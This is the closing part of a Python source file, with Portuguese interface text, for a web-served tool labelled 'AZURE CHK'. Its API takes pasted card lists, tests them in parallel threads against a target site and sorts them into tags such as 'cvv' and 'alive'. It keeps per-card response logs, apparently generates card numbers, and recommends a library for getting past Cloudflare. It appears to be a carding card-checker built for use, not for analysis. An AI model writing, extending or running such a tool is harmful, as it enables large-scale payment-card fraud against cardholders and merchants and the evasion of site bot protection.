 GEN_LINES.length=0;GSEEN.clear();
 $("g-logs").innerHTML="";genPintar(0,0);genStatus("wait","Aguardando");};
$("g-copy").onclick=async()=>{
 const t=genCopyText();
 if(!t)return;
 if(await copyText(t)){
  const b=$("g-copy");b.textContent="Copiado";
  setTimeout(()=>b.textContent="Copiar",1200);
 }
};
$("g-cp2").onclick=()=>$("g-copy").click();
$("g-exp").onclick=()=>{const a=document.createElement("a");a.href="/api/gen/export";
 a.download="gen.txt";a.click();};

elDraw();
connect();
wake();
</script>
</body></html>"""
# ================================================================ HTTP
class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _begin(self):
        self._s = None
        self._new_sid = ""
        self._ck = False

    def _sess(self):
        if self._s is not None:
            return self._s
        sid = ""
        for part in (self.headers.get("Cookie") or "").split(";"):
            k, _, v = part.strip().partition("=")
            if k == "sid" and SID_RE.fullmatch(v or ""):
                sid = v
                break
        if not sid:
            sid = secrets.token_hex(8)
            self._new_sid = sid
        self._s = sess_get(sid)
        return self._s

    def _cookie(self):
        if self._new_sid and not self._ck:
            self._ck = True
            self.send_header("Set-Cookie",
                             f"sid={self._new_sid}; Path=/; Max-Age=2592000; "
                             f"SameSite=Lax; HttpOnly")

    def _send(self, code, body=b"", ctype="application/json", extra=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self._cookie()
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def _json(self, obj, code=200):
        self._send(code, json.dumps(obj), "application/json")

    def _read_json(self):
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if not n:
                return {}
            return json.loads(self.rfile.read(n).decode("utf-8", "replace"))
        except Exception:
            return {}

    def do_GET(self):
        self._begin()
        p = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(p.query)
        path = p.path
        s = self._sess()

        if path in ("/", "/index.html"):
            return self._send(200, PAGE, "text/html; charset=utf-8")

        if path == "/api/stream":
            return self._stream(s)

        if path == "/api/chk/state":
            st = s.state
            with s.lock:
                return self._json({
                    "running": st["running"], "total": st["total"],
                    "done": st["done"], "alive": st["alive"],
                    "rate": st["rate"], "stats": dict(st["stats"]),
                    "results": {t: list(st["results"][t]) for t in CHK_TAGS},
                    "audit": list(st["audit"]), "el": s.elapsed(),
                    "tls": transport(),
                })

        if path == "/api/gen/state":
            gs = s.gstate
            with s.lock:
                return self._json({"running": gs["running"],
                                   "done": gs["done"], "total": gs["total"],
                                   "lines": list(gs["lines"]),
                                   "meta": dict(gs["meta"])})

        if path == "/api/chk/export":
            tag = (qs.get("tag") or ["cvv"])[0]
            if tag == "raw":
                with s.lock:
                    recs = list(s.state["audit"])
                out = []
                for r in recs:
                    out.append(f'#{r["i"]} {r["cc"]} | HTTP {r["http"]} | {r["ct"]} | '
                               f'{r["ms"]}ms | {r["att"]}x | tag={r["tag"]}')
                    out.append(r["body"])
                    out.append("")
                body = "\n".join(out)
            else:
                with s.lock:
                    body = "\n".join(s.state["results"].get(tag, []))
            return self._send(200, body, "text/plain; charset=utf-8",
                              {"Content-Disposition": f'attachment; filename="chk_{tag}.txt"'})

        if path == "/api/gen/export":
            with s.lock:
                body = "\n".join(s.gstate["lines"])
            return self._send(200, body, "text/plain; charset=utf-8",
                              {"Content-Disposition": 'attachment; filename="gen.txt"'})

        return self._send(404, "not found", "text/plain; charset=utf-8")

    def _stream(self, s):
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Connection", "keep-alive")
        self.send_header("X-Accel-Buffering", "no")
        self._cookie()
        self.end_headers()
        sub = Sub()
        s.subs.append(sub)
        try:
            while True:
                try:
                    msg = sub.q.get(timeout=15)
                    self.wfile.write(f"data: {msg}\n\n".encode())
                    self.wfile.flush()
                except queue.Empty:
                    self.wfile.write(b": ping\n\n")
                    self.wfile.flush()
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass
        finally:
            sub.dead = True
            try:
                s.subs.remove(sub)
            except ValueError:
                pass

    def do_POST(self):
        self._begin()
        p = urllib.parse.urlparse(self.path)
        path = p.path
        d = self._read_json()
        s = self._sess()

        if path == "/api/chk/format":
            linhas = normalize(d.get("raw") or "")
            return self._json({"n": len(linhas), "txt": "\n".join(linhas)})

        if path == "/api/chk/count":
            return self._json({"n": len(normalize(d.get("raw") or ""))})

        if path == "/api/chk/start":
            raw = d.get("raw") or ""
            cards = normalize(raw)
            if not cards:
                return self._json({"ok": False, "msg": "Nenhuma linha valida"})

            ok, motivo = preflight()
            if not ok:
                return self._json({"ok": False,
                                   "msg": f"Site sem resposta real: {motivo}"})

            workers = max(1, min(HARD_MAX, _int(d.get("power"), START_T)))
            set_retries(s, d.get("retries", RETRIES))
            with s.lock:
                s.state["tls"] = transport()
                busy = s.state["running"]
            if busy:
                chk_stop(s)
                time.sleep(0.15)
            threading.Thread(target=chk_run_job, args=(s, cards, workers),
                             daemon=True).start()
            return self._json({"ok": True, "n": len(cards), "tls": transport()})

        if path == "/api/chk/stop":
            chk_stop(s)
            return self._json({"ok": True})

        if path == "/api/chk/power":
            set_power(s, d.get("v"))
            return self._json({"ok": True})

        if path == "/api/chk/retries":
            set_retries(s, d.get("v"))
            return self._json({"ok": True})

        if path == "/api/chk/clear_tag":
            clear_tag(s, d.get("tag") or "")
            return self._json({"ok": True})

        if path == "/api/chk/clear":
            chk_clear(s)
            return self._json({"ok": True})

        if path == "/api/chk/wipe":
            chk_wipe(s)
            return self._json({"ok": True})

        if path == "/api/gen/start":
            try:
                cfg = montar_cfg(d)
            except (ValueError, TypeError) as e:
                return self._json({"ok": False, "msg": str(e)})
            threading.Thread(target=gen_run_job, args=(s, cfg), daemon=True).start()
            return self._json({"ok": True, "n": cfg["qty"]})

        if path == "/api/gen/stop":
            gen_stop(s)
            return self._json({"ok": True})

        if path == "/api/gen/wipe":
            gen_wipe(s)
            return self._json({"ok": True})

        return self._json({"ok": False, "msg": "rota invalida"}, 404)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=int(os.environ.get("PORT") or 8800))
    ap.add_argument("--bind", default="0.0.0.0" if os.environ.get("PORT") else "127.0.0.1")
    ap.add_argument("--no-browser", action="store_true")
    args = ap.parse_args()

    ensure_dir(DATA_DIR)
    threading.Thread(target=sess_gc, daemon=True).start()

    srv = ThreadingHTTPServer((args.bind, args.port), Handler)
    srv.daemon_threads = True
    url = f"http://127.0.0.1:{args.port}/"
    print(f"AZURE CHK -> {url} (bind {args.bind})")
    print(f"transporte TLS: {transport()}"
          + ("" if HAS_CFFI else "  (instale curl_cffi p/ passar Cloudflare)"))
    if not args.no_browser and args.bind.startswith("127."):
        threading.Timer(1.0, lambda: webbrowser.open(url)).start()
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
